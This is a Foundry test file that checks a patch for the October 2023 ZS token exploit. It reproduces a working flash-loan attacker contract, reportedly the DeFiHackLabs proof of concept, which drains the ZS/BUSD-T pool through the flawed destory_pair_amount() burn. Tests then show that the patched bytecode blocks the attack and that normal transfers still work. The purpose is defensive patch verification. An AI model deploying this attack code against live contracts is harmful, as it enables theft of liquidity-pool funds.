// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ZS (Oct 2023) pool-reserve burn.
//
// The fix (patch/fix.diff): destory_pair_amount() no longer burns the pending
// Burnamount out of the ZS/BUSD-T pair and no longer calls pair.sync(); it only
// clears the counter. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/contracts/ZS.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-10-ZS_exp --match-path test/ZS_patch.sol -vv

interface IZSP {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
    function Burnamount() external view returns (uint256);
    function destory_pair_amount() external;
}

interface IERC20P {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IRouterP {
    function swapExactETHForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory);
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
}

interface IV3FlashP {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

IZSP constant ZS = IZSP(0x12b3B6b1055B8Ad1aE8F60a0B6C79A9825Bcb4bC);
IERC20P constant BUSDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
IRouterP constant ROUTER = IRouterP(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IV3FlashP constant BUSDT_USDC = IV3FlashP(0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb);
IPairP constant ZS_BUSDT = IPairP(0x162888d39Cfb0990699aD1EA252521b2982ad690);

/// The DeFiHackLabs `AttackContract` from test/ZS_exp.sol, unchanged apart from the
/// interface names, so the same attack runs against both versions of ZS.
contract ZSPatchAttacker {
    address private immutable exploiter;

    // The ZS buys must happen inside the constructor (extcodesize == 0 bypasses ZS's
    // isContract() checks), exactly as in the PoC.
    constructor() payable {
        exploiter = msg.sender;
        BUSDT.approve(address(ROUTER), type(uint256).max);
        WBNBToBUSDT();
        BUSDTToZS();
        BUSDT.transfer(address(ZS_BUSDT), 1);
        ZS.transfer(address(ZS_BUSDT), 1e18);
        ZS_BUSDT.sync();
    }

    function exploitZS() external {
        uint256 ZSAmountOut = (ZS.balanceOf(address(ZS_BUSDT)) - ZS.Burnamount()) - 1;
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(ZS);
        uint256[] memory amountsIn = ROUTER.getAmountsIn(ZSAmountOut, path);
        uint256 flashBUSDTAmount = (amountsIn[0] + 1000e18) - BUSDT.balanceOf(address(this));
        bytes memory data = abi.encode(flashBUSDTAmount);
        BUSDT_USDC.flash(address(this), flashBUSDTAmount, 0, data);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata data) external {
        uint256 amountToRepayFlash = abi.decode(data, (uint256));
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(ZS);
        uint256[] memory amountsOut = ROUTER.getAmountsOut(BUSDT.balanceOf(address(this)) - 1000e18, path);
        ZS_BUSDT.swap(amountsOut[1], 0, address(this), bytes("_"));

        // Call to flawed function
        ZS.destory_pair_amount();
        path[0] = address(ZS);
        path[1] = address(BUSDT);
        amountsOut = ROUTER.getAmountsOut(ZS.balanceOf(address(this)), path);
        BUSDT.transfer(address(ZS_BUSDT), 1);
        ZS.transfer(address(ZS_BUSDT), ZS.balanceOf(address(this)));
        ZS_BUSDT.swap(0, amountsOut[1], address(this), bytes(""));

        BUSDT.transfer(address(BUSDT_USDC), amountToRepayFlash + fee0);
        BUSDT.transfer(exploiter, BUSDT.balanceOf(address(this)));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        BUSDT.transfer(address(ZS_BUSDT), BUSDT.balanceOf(address(this)) - 1000e18);
    }

    function WBNBToBUSDT() private {
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = address(BUSDT);
        ROUTER.swapExactETHForTokens{value: address(this).balance}(0, path, address(this), block.timestamp + 1000);
    }

    function BUSDTToZS() private {
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(ZS);
        ROUTER.swapExactTokensForTokens(
            BUSDT.balanceOf(address(this)) / 2, 0, path, address(this), block.timestamp + 1000
        );
    }
}

contract ZSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x12b3b6b1055b8ad1ae8f60a0b6c79a9825bcb4bc.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 32_429_591);
        vm.label(address(ZS), "ZS");
        vm.label(address(BUSDT), "BUSDT");
        vm.label(address(ZS_BUSDT), "ZS_BUSDT");
        vm.label(address(BUSDT_USDC), "BUSDT_USDC");
    }

    function _applyPatch() internal {
        vm.etch(address(ZS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// First transaction of the PoC: deploy the attacker with 0.1 BNB, then advance 2 blocks.
    function _position() internal returns (ZSPatchAttacker attacker) {
        vm.deal(address(this), 0.1 ether);
        deal(address(BUSDT), address(this), 0);
        // CREATE2: the fork state already has code at this test contract's first CREATE
        // address (the same CreateCollision that breaks test/ZS_exp.sol offline).
        attacker = new ZSPatchAttacker{value: 0.1 ether, salt: bytes32(uint256(0x25))}();
        vm.roll(block.number + 2);
    }

    /// Control: the unpatched contract lets the attacker drain the pool's BUSD-T.
    function test_vulnerable_exploitDrainsPool() public {
        ZSPatchAttacker attacker = _position();
        uint256 poolBefore = BUSDT.balanceOf(address(ZS_BUSDT));
        attacker.exploitZS();
        uint256 profit = BUSDT.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: exploiter BUSD-T profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD-T before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD-T after", BUSDT.balanceOf(address(ZS_BUSDT)), 18);
        assertGt(profit, 14_000 ether, "vulnerable ZS pool should be drained");
        assertLt(BUSDT.balanceOf(address(ZS_BUSDT)), 1 ether, "pool BUSD-T side emptied");
    }

    /// The patched contract: the same attack cannot repay its flash loan and reverts;
    /// the pool keeps its BUSD-T and ZS, the exploiter gets nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ZSPatchAttacker attacker = _position();
        uint256 poolBusdtBefore = BUSDT.balanceOf(address(ZS_BUSDT));
        uint256 poolZsBefore = ZS.balanceOf(address(ZS_BUSDT));
        (uint112 r0Before, uint112 r1Before,) = ZS_BUSDT.getReserves();
        emit log_named_decimal_uint("patched: pending Burnamount", ZS.Burnamount(), 18);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.exploitZS();

        (uint112 r0After, uint112 r1After,) = ZS_BUSDT.getReserves();
        emit log_named_decimal_uint("patched: pool BUSD-T before", poolBusdtBefore, 18);
        emit log_named_decimal_uint("patched: pool BUSD-T after", BUSDT.balanceOf(address(ZS_BUSDT)), 18);
        emit log_named_decimal_uint("patched: exploiter BUSD-T", BUSDT.balanceOf(address(this)), 18);
        assertEq(BUSDT.balanceOf(address(this)), 0, "exploiter gets no BUSD-T");
        assertEq(BUSDT.balanceOf(address(ZS_BUSDT)), poolBusdtBefore, "pool keeps its BUSD-T");
        assertEq(ZS.balanceOf(address(ZS_BUSDT)), poolZsBefore, "pool keeps its ZS");
        assertEq(r0After, r0Before, "ZS reserve unchanged");
        assertEq(r1After, r1Before, "BUSD-T reserve unchanged");
    }

    /// The burn itself, isolated: on the patched token, firing destory_pair_amount() with a
    /// pending Burnamount clears the counter but leaves the pair's balance and reserves alone.
    function test_patched_pendingBurnLeavesPoolIntact() public {
        _applyPatch();
        uint256 pending = ZS.Burnamount();
        assertGt(pending, 0, "a burn is pending at the fork block");
        uint256 poolZsBefore = ZS.balanceOf(address(ZS_BUSDT));
        (uint112 r0Before, uint112 r1Before,) = ZS_BUSDT.getReserves();

        vm.prank(makeAddr("anyone"));
        ZS.destory_pair_amount();

        (uint112 r0After, uint112 r1After,) = ZS_BUSDT.getReserves();
        assertEq(ZS.Burnamount(), 0, "pending counter cleared");
        assertEq(ZS.balanceOf(address(ZS_BUSDT)), poolZsBefore, "no ZS burned from the pair");
        assertEq(r0After, r0Before, "ZS reserve unchanged");
        assertEq(r1After, r1Before, "BUSD-T reserve unchanged");
    }

    /// The token still works for honest users: a wallet transfer goes through (and fires
    /// destory_pair_amount() internally, which now leaves the pool alone), and a router sell
    /// pays out BUSD-T and books the sold amount into Burnamount.
    function test_patched_transfersAndSellsStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(ZS), alice, 1_000_000 ether);
        // The attack never reads transferFee (slot 16) or dayrate (slot 21), so the offline
        // fork snapshot lacks them and they read 0. Restore their real values at block
        // 32,429,591 (`cast storage 0x12b3...b4bC 16|21 --block 32429591` = 30 and 5).
        vm.store(address(ZS), bytes32(uint256(16)), bytes32(uint256(30)));
        vm.store(address(ZS), bytes32(uint256(21)), bytes32(uint256(5)));

        // Wallet-to-wallet transfer: bob receives the amount minus the 3% transfer fee.
        assertGt(ZS.Burnamount(), 0, "a burn is pending at the fork block");
        uint256 poolZsBefore = ZS.balanceOf(address(ZS_BUSDT));
        (uint112 r0Before, uint112 r1Before,) = ZS_BUSDT.getReserves();
        uint256 feeBefore = ZS.balanceOf(address(ZS));
        vm.prank(alice);
        ZS.transfer(bob, 1_000 ether);
        uint256 fee = ZS.balanceOf(address(ZS)) - feeBefore;
        assertEq(ZS.balanceOf(bob), 970 ether, "bob receives 97%");
        assertEq(fee, 30 ether, "3% transfer fee to the token contract");
        assertEq(ZS.balanceOf(alice), 999_000 ether, "alice debited");
        assertEq(ZS.Burnamount(), 0, "the transfer fired the pending burn");
        (uint112 r0Mid, uint112 r1Mid,) = ZS_BUSDT.getReserves();
        assertEq(ZS.balanceOf(address(ZS_BUSDT)), poolZsBefore, "no ZS burned from the pair");
        assertEq(r0Mid, r0Before, "ZS reserve unchanged");
        assertEq(r1Mid, r1Before, "BUSD-T reserve unchanged");

        // Sell through the router (under the 0.5%/day cap): alice gets BUSD-T.
        uint256 burnBefore = ZS.Burnamount();
        address[] memory path = new address[](2);
        path[0] = address(ZS);
        path[1] = address(BUSDT);
        vm.startPrank(alice);
        ZS.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            4_000 ether, 0, path, alice, block.timestamp + 1000
        );
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice BUSD-T from a 4,000 ZS sell", BUSDT.balanceOf(alice), 18);
        assertGt(BUSDT.balanceOf(alice), 0, "seller is paid in BUSD-T");
        assertEq(ZS.Burnamount(), burnBefore + 4_000 ether, "sell still books Burnamount");
    }
}
